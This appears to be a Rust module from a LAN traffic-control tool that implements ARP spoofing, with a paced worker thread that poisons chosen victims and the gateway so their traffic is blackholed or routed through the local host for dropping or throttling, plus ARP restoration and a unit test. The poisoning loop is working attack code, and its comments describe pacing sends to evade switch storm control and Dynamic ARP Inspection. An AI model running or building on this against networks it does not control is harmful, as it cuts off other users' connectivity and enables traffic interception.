use parking_lot::RwLock;
use std::collections::{HashMap, HashSet};
use std::net::Ipv4Addr;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::Duration;

pub static SPOOFER_TARGET_ADD_COUNT: AtomicU64 = AtomicU64::new(0);

pub fn target_add_count() -> u64 {
    SPOOFER_TARGET_ADD_COUNT.load(Ordering::SeqCst)
}

pub fn reset_target_add_count() {
    SPOOFER_TARGET_ADD_COUNT.store(0, Ordering::SeqCst);
}

use crate::spoofer::raw_l2::{craft_arp_reply, craft_directed_arp_request, RawL2Sender};
use crate::types::{Host, HostStatus, MacAddress};

/// Locally administered unicast blackhole MAC address.
/// Frames sent to this address are silently dropped by the switch/AP at L2,
/// preventing the blocked victim's packet flood from saturating the local host's adapter.
pub const BLACKHOLE_MAC: MacAddress = MacAddress([0x02, 0xbf, 0x00, 0x00, 0x00, 0x01]);

/// Sends one poisoning frame, returning the error text when the send fails.
///
/// Callers aggregate failures over a whole sweep before logging, because a broken Npcap
/// install or a detached adapter makes every frame fail at the refresh cadence (up to eight
/// frames per host per cycle). Discarding these errors silently would leave the device list
/// showing `Blocked`/`Limited` long after poisoning stopped working.
fn send_poison_frame(sender: &RawL2Sender, frame: &[u8]) -> Result<(), String> {
    sender.send_frame(frame).map_err(|e| e.to_string())
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SpooferMode {
    /// MITM kernel drop: Victims send traffic to local host MAC, dropped by WinDivert kernel filter
    Mitm,
    /// L2 blackholing: Victims send traffic to BLACKHOLE_MAC, silently dropped by L2 switch/AP
    Blackhole,
}

#[derive(Clone)]
pub struct ArpSpoofer {
    sender: Arc<RwLock<Option<RawL2Sender>>>,
    local_mac: MacAddress,
    gateway_ip: Ipv4Addr,
    gateway_mac: MacAddress,
    targets: Arc<RwLock<HashMap<Ipv4Addr, Host>>>,
    excluded_ips: Arc<RwLock<HashSet<Ipv4Addr>>>,
    excluded_macs: Arc<RwLock<HashSet<MacAddress>>>,
    running: Arc<AtomicBool>,
    mode: Arc<RwLock<SpooferMode>>,
    worker_handle: Arc<parking_lot::Mutex<Option<thread::JoinHandle<()>>>>,
    refresh_interval_ms: Arc<AtomicU64>,
    owner_token: Arc<()>,
}

impl ArpSpoofer {
    pub fn new_inactive(
        local_mac: MacAddress,
        gateway_ip: Ipv4Addr,
        gateway_mac: MacAddress,
    ) -> Self {
        Self {
            sender: Arc::new(RwLock::new(None)),
            local_mac,
            gateway_ip,
            gateway_mac,
            targets: Arc::new(RwLock::new(HashMap::new())),
            excluded_ips: Arc::new(RwLock::new(HashSet::new())),
            excluded_macs: Arc::new(RwLock::new(HashSet::new())),
            running: Arc::new(AtomicBool::new(false)),
            mode: Arc::new(RwLock::new(SpooferMode::Mitm)),
            worker_handle: Arc::new(parking_lot::Mutex::new(None)),
            refresh_interval_ms: Arc::new(AtomicU64::new(1200)),
            owner_token: Arc::new(()),
        }
    }

    /// Creates an ArpSpoofer equipped with a dummy sender for hermetic tests without Npcap.
    pub fn new_with_dummy_sender_for_testing(
        local_mac: MacAddress,
        gateway_ip: Ipv4Addr,
        gateway_mac: MacAddress,
    ) -> Self {
        Self {
            sender: Arc::new(RwLock::new(Some(RawL2Sender::new_dummy_for_testing()))),
            local_mac,
            gateway_ip,
            gateway_mac,
            targets: Arc::new(RwLock::new(HashMap::new())),
            excluded_ips: Arc::new(RwLock::new(HashSet::new())),
            excluded_macs: Arc::new(RwLock::new(HashSet::new())),
            running: Arc::new(AtomicBool::new(false)),
            mode: Arc::new(RwLock::new(SpooferMode::Mitm)),
            worker_handle: Arc::new(parking_lot::Mutex::new(None)),
            refresh_interval_ms: Arc::new(AtomicU64::new(1200)),
            owner_token: Arc::new(()),
        }
    }

    pub fn new(
        iface_name: &str,
        local_mac: MacAddress,
        gateway_ip: Ipv4Addr,
        gateway_mac: MacAddress,
    ) -> Self {
        let sender = match RawL2Sender::open(iface_name) {
            Ok(s) => Some(s),
            Err(e) => {
                eprintln!("[WARN] L2 raw injection initialization: {}", e);
                None
            }
        };

        Self {
            sender: Arc::new(RwLock::new(sender)),
            local_mac,
            gateway_ip,
            gateway_mac,
            targets: Arc::new(RwLock::new(HashMap::new())),
            excluded_ips: Arc::new(RwLock::new(HashSet::new())),
            excluded_macs: Arc::new(RwLock::new(HashSet::new())),
            running: Arc::new(AtomicBool::new(false)),
            mode: Arc::new(RwLock::new(SpooferMode::Mitm)),
            worker_handle: Arc::new(parking_lot::Mutex::new(None)),
            refresh_interval_ms: Arc::new(AtomicU64::new(1200)),
            owner_token: Arc::new(()),
        }
    }

    pub fn set_refresh_interval_ms(&self, ms: u64) {
        self.refresh_interval_ms
            .store(ms.clamp(500, 5000), Ordering::Relaxed);
    }

    pub fn refresh_interval_ms(&self) -> u64 {
        self.refresh_interval_ms.load(Ordering::Relaxed)
    }

    pub fn mode(&self) -> SpooferMode {
        *self.mode.read()
    }

    pub fn set_mode(&self, mode: SpooferMode) {
        *self.mode.write() = mode;
    }

    pub fn has_sender(&self) -> bool {
        self.sender.read().is_some()
    }

    pub fn target_count(&self) -> usize {
        self.targets.read().len()
    }

    pub fn set_exclusions(&self, ips: HashSet<Ipv4Addr>, macs: HashSet<MacAddress>) {
        *self.excluded_ips.write() = ips;
        *self.excluded_macs.write() = macs;
    }

    pub fn add(&self, host: Host) -> Result<(), String> {
        if self.sender.read().is_none() {
            return Err(
                "Cannot add target: raw Layer 2 packet injection sender is not initialized (Npcap unavailable)"
                    .into(),
            );
        }
        if self.gateway_mac.is_zero() || self.local_mac.is_zero() {
            return Err(
                "Cannot add target: gateway or local MAC address is unresolved (00:00:00:00:00:00)"
                    .into(),
            );
        }
        if host.ip == self.gateway_ip {
            return Err("Gateway IP cannot be added as a spoofer target".into());
        }
        if self.excluded_ips.read().contains(&host.ip) {
            return Err(format!(
                "Target IP {} is explicitly excluded from enforcement scope",
                host.ip
            ));
        }
        if self.excluded_macs.read().contains(&host.mac) {
            return Err(format!(
                "Target MAC {} is explicitly excluded from enforcement scope",
                host.mac
            ));
        }
        if host.ip.is_unspecified()
            || host.ip.is_loopback()
            || host.ip.is_broadcast()
            || host.ip.is_multicast()
        {
            return Err(format!("Invalid non-unicast target IP: {}", host.ip));
        }
        if host.mac == self.gateway_mac {
            return Err("Gateway MAC cannot be added as a spoofer target".into());
        }
        if host.mac.is_zero() || host.mac.is_broadcast() || (host.mac.0[0] & 1 != 0) {
            return Err(format!(
                "Invalid non-unicast target MAC address: {}",
                host.mac
            ));
        }
        self.targets.write().insert(host.ip, host);
        SPOOFER_TARGET_ADD_COUNT.fetch_add(1, Ordering::SeqCst);
        self.start_worker();
        Ok(())
    }

    pub fn update_status(&self, ip: &Ipv4Addr, status: crate::types::HostStatus) {
        if let Some(target) = self.targets.write().get_mut(ip) {
            target.status = status;
        }
    }

    pub fn remove(&self, ip: &Ipv4Addr) {
        if let Some(host) = self.targets.write().remove(ip) {
            self.restore(&host);
        }
    }

    pub fn remove_targets(&self, ips: &[Ipv4Addr]) {
        let mut removed = Vec::new();
        {
            let mut targets = self.targets.write();
            for ip in ips {
                if let Some(host) = targets.remove(ip) {
                    removed.push(host);
                }
            }
        }
        self.restore_all(&removed);
    }

    pub fn stop(&self) {
        self.running.store(false, Ordering::SeqCst);
        if let Some(handle) = self.worker_handle.lock().take() {
            let _ = handle.join();
        }
        let targets = self
            .targets
            .write()
            .drain()
            .map(|(_, h)| h)
            .collect::<Vec<_>>();
        self.restore_all(&targets);
    }

    pub fn restore(&self, host: &Host) {
        self.restore_all(std::slice::from_ref(host));
    }

    pub fn restore_all(&self, targets: &[Host]) {
        if targets.is_empty() {
            return;
        }
        if let Some(ref sender) = *self.sender.read() {
            let num_hosts = targets.len();
            let per_host_delay = if num_hosts <= 5 {
                Duration::from_millis(10)
            } else {
                let micros = (300_000 / num_hosts).clamp(500, 5000) as u64;
                Duration::from_micros(micros)
            };

            let passes = if num_hosts <= 10 { 3 } else { 2 };
            for pass in 0..passes {
                for host in targets {
                    // Restore host: tell host that gateway is at genuine gateway_mac.
                    // The Ethernet source MAC is the local adapter's MAC (the transmitting
                    // station), not the gateway's MAC.
                    let pkt_host = craft_arp_reply(
                        host.mac,
                        self.local_mac,
                        self.gateway_ip,
                        self.gateway_mac,
                        host.ip,
                        host.mac,
                    );
                    if let Err(e) = sender.send_frame(&pkt_host) {
                        eprintln!(
                            "[WARN] ARP restoration failed for host {} (target reply): {}",
                            host.ip, e
                        );
                    }

                    // Restore gateway: tell gateway that host is at genuine host.mac.
                    // The Ethernet source MAC is the local adapter's MAC (the transmitting
                    // station), not the host's MAC.
                    let pkt_gw = craft_arp_reply(
                        self.gateway_mac,
                        self.local_mac,
                        host.ip,
                        host.mac,
                        self.gateway_ip,
                        self.gateway_mac,
                    );
                    if let Err(e) = sender.send_frame(&pkt_gw) {
                        eprintln!(
                            "[WARN] ARP restoration failed for host {} (gateway reply): {}",
                            host.ip, e
                        );
                    }

                    thread::sleep(per_host_delay);
                }
                if pass + 1 < passes {
                    thread::sleep(Duration::from_millis(40));
                }
            }

            // Probe target hosts to verify restoration
            for host in targets {
                // Send a directed ARP probe so the target refreshes its gateway
                // cache entry. The probe frames are sent with the local adapter's
                // MAC as the sender, so they cannot re-poison the routes we just
                // restored.
                let probe = craft_directed_arp_request(
                    host.mac,
                    self.local_mac,
                    self.gateway_ip,
                    self.gateway_mac,
                    host.ip,
                );
                if let Err(e) = sender.send_frame(&probe) {
                    eprintln!("[WARN] ARP restoration probe failed for {}: {}", host.ip, e);
                }
            }
        }
    }

    fn start_worker(&self) {
        if self.running.swap(true, Ordering::SeqCst) {
            return;
        }

        let targets = Arc::clone(&self.targets);
        let sender = Arc::clone(&self.sender);
        let running = Arc::clone(&self.running);
        let mode = Arc::clone(&self.mode);
        let refresh_interval_ms = Arc::clone(&self.refresh_interval_ms);
        let local_mac = self.local_mac;
        let gateway_ip = self.gateway_ip;
        let gateway_mac = self.gateway_mac;

        let handle = thread::spawn(move || {
            // Failed poisoning sends accumulated across the current outage. Used to report one
            // warning when sends start failing and one when a full sweep succeeds again,
            // instead of one line per frame per host.
            let mut outage_failures: u64 = 0;

            while running.load(Ordering::Relaxed) {
                let hosts: Vec<Host> = targets.read().values().cloned().collect();
                if hosts.is_empty() {
                    for _ in 0..2 {
                        if !running.load(Ordering::Relaxed) {
                            break;
                        }
                        thread::sleep(Duration::from_millis(100));
                    }
                    continue;
                }

                let current_mode = *mode.read();
                let num_hosts = hosts.len();

                // Paced ARP refresh (defaulting to 1.0 - 1.5s) to avoid switch storm-control and DAI triggers
                let interval_ms = refresh_interval_ms.load(Ordering::Relaxed).clamp(500, 5000);
                let target_cycle = Duration::from_millis(interval_ms);
                let per_host_delay = if num_hosts <= 10 {
                    Duration::ZERO
                } else {
                    let micros = ((interval_ms * 400) / num_hosts as u64).clamp(400, 2500);
                    Duration::from_micros(micros)
                };
                let is_small_network = num_hosts <= 5;

                let sweep_start = std::time::Instant::now();
                let mut sweep_failures: u64 = 0;
                let mut first_failure: Option<String> = None;

                if let Some(ref s) = *sender.read() {
                    for host in &hosts {
                        if !running.load(Ordering::Relaxed) {
                            break;
                        }

                        // Determine target MAC for poisoning based on status and spoofer mode:
                        // - For Blocked: if SpooferMode::Blackhole, use BLACKHOLE_MAC so traffic is
                        //   dropped at L2 by the switch/AP. If SpooferMode::Mitm, route to local_mac
                        //   so WinDivert kernel filter drops packets.
                        // - For Limited: route to local_mac so WinDivert can shape packets.
                        let (spoof_gw_mac, spoof_host_mac) = match host.status {
                            HostStatus::Blocked(dir) => {
                                let block_target_mac = match current_mode {
                                    SpooferMode::Blackhole => BLACKHOLE_MAC,
                                    SpooferMode::Mitm => local_mac,
                                };
                                let gw_mac = if dir.includes_outgoing() {
                                    block_target_mac
                                } else {
                                    local_mac
                                };
                                let h_mac = if dir.includes_incoming() {
                                    block_target_mac
                                } else {
                                    local_mac
                                };
                                (gw_mac, h_mac)
                            }
                            _ => (local_mac, local_mac),
                        };

                        // 1. Poison Target Host: Gateway IP is at spoof_gw_mac.
                        // We transmit directed unicast ARP frames (eth_dst = host.mac) to ensure only the
                        // intended victim is poisoned. We NEVER broadcast this frame (eth_dst != FF:FF:FF:FF:FF:FF)
                        // to avoid poisoning unrelated hosts or triggering gateway router IP conflict detection.
                        let pkt_host_req = craft_directed_arp_request(
                            host.mac,
                            local_mac,
                            gateway_ip,
                            spoof_gw_mac,
                            host.ip,
                        );
                        let pkt_host_reply = craft_arp_reply(
                            host.mac,
                            local_mac,
                            gateway_ip,
                            spoof_gw_mac,
                            host.ip,
                            host.mac,
                        );
                        // 2. Poison Gateway Router: Host IP is at spoof_host_mac.
                        // Transmit directed unicast frames (eth_dst = gateway_mac).
                        let pkt_gw_req = craft_directed_arp_request(
                            gateway_mac,
                            local_mac,
                            host.ip,
                            spoof_host_mac,
                            gateway_ip,
                        );
                        let pkt_gw_reply = craft_arp_reply(
                            gateway_mac,
                            local_mac,
                            host.ip,
                            spoof_host_mac,
                            gateway_ip,
                            gateway_mac,
                        );
                        // Send the frames for steps 1 and 2. Small/medium target sets get a
                        // second pass to survive Wi-Fi/Ethernet drops.
                        let frames: [(&[u8], &str); 4] = [
                            (&pkt_host_req, "target request"),
                            (&pkt_host_reply, "target reply"),
                            (&pkt_gw_req, "gateway request"),
                            (&pkt_gw_reply, "gateway reply"),
                        ];
                        let passes = if is_small_network { 2 } else { 1 };
                        for pass in 0..passes {
                            for &(frame, kind) in &frames {
                                if let Err(err) = send_poison_frame(s, frame) {
                                    sweep_failures += 1;
                                    first_failure.get_or_insert_with(|| {
                                        if pass == 0 {
                                            format!("host {} ({}): {}", host.ip, kind, err)
                                        } else {
                                            format!("host {} ({} burst): {}", host.ip, kind, err)
                                        }
                                    });
                                }
                            }
                        }

                        // Micro-pace between consecutive hosts if in large target mode
                        if per_host_delay > Duration::ZERO {
                            thread::sleep(per_host_delay);
                        }
                    }
                }

                // Report poisoning-send health once per sweep: one warning when an outage
                // starts and one when a whole sweep succeeds again. Deciding per sweep (rather
                // than resetting on the first successful frame) keeps one recovering host from
                // masking another host that is still failing.
                if sweep_failures > 0 {
                    if outage_failures == 0 {
                        eprintln!(
                            "[WARN] ARP poisoning send failed ({} frame(s) this sweep, first: {}). Devices still show as Blocked/Limited but are no longer being poisoned; check that Npcap is installed and the adapter link is up.",
                            sweep_failures,
                            first_failure.as_deref().unwrap_or("unknown")
                        );
                    }
                    outage_failures += sweep_failures;
                } else if outage_failures > 0 {
                    eprintln!(
                        "[WARN] ARP poisoning sends are succeeding again after {} failed send(s); traffic control is effective again.",
                        outage_failures
                    );
                    outage_failures = 0;
                }

                // Sleep the remainder of target_cycle in responsive 20ms chunks
                let elapsed = sweep_start.elapsed();
                if elapsed < target_cycle {
                    let mut remaining = target_cycle - elapsed;
                    while remaining > Duration::ZERO && running.load(Ordering::Relaxed) {
                        let chunk = remaining.min(Duration::from_millis(20));
                        thread::sleep(chunk);
                        remaining = remaining.saturating_sub(chunk);
                    }
                }
            }
        });
        *self.worker_handle.lock() = Some(handle);
    }
}

impl Drop for ArpSpoofer {
    fn drop(&mut self) {
        // Only run destructive teardown when the last clone drops
        if Arc::strong_count(&self.owner_token) <= 1 {
            self.stop();
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_spoofer_add_rejects_excluded_ip_and_mac() {
        let local_mac = MacAddress([0x00, 0x11, 0x22, 0x33, 0x44, 0x55]);
        let gw_ip = Ipv4Addr::new(192, 168, 1, 1);
        let gw_mac = MacAddress([0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff]);
        let spoofer = ArpSpoofer::new_with_dummy_sender_for_testing(local_mac, gw_ip, gw_mac);

        let excluded_ip = Ipv4Addr::new(192, 168, 1, 50);
        let excluded_mac = MacAddress([0x02, 0x11, 0x22, 0x33, 0x44, 0x66]);
        let mut ips = HashSet::new();
        ips.insert(excluded_ip);
        let mut macs = HashSet::new();
        macs.insert(excluded_mac);
        spoofer.set_exclusions(ips, macs);

        let host_by_ip = Host::new(
            1,
            excluded_ip,
            MacAddress([0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0x01]),
            "excluded-ip".to_string(),
            "TestVendor".to_string(),
        );
        let err_ip = spoofer.add(host_by_ip).unwrap_err();
        assert!(err_ip.contains("excluded"), "Unexpected error: {}", err_ip);

        let host_by_mac = Host::new(
            2,
            Ipv4Addr::new(192, 168, 1, 51),
            excluded_mac,
            "excluded-mac".to_string(),
            "TestVendor".to_string(),
        );
        let err_mac = spoofer.add(host_by_mac).unwrap_err();
        assert!(
            err_mac.contains("excluded"),
            "Unexpected error: {}",
            err_mac
        );
    }
}
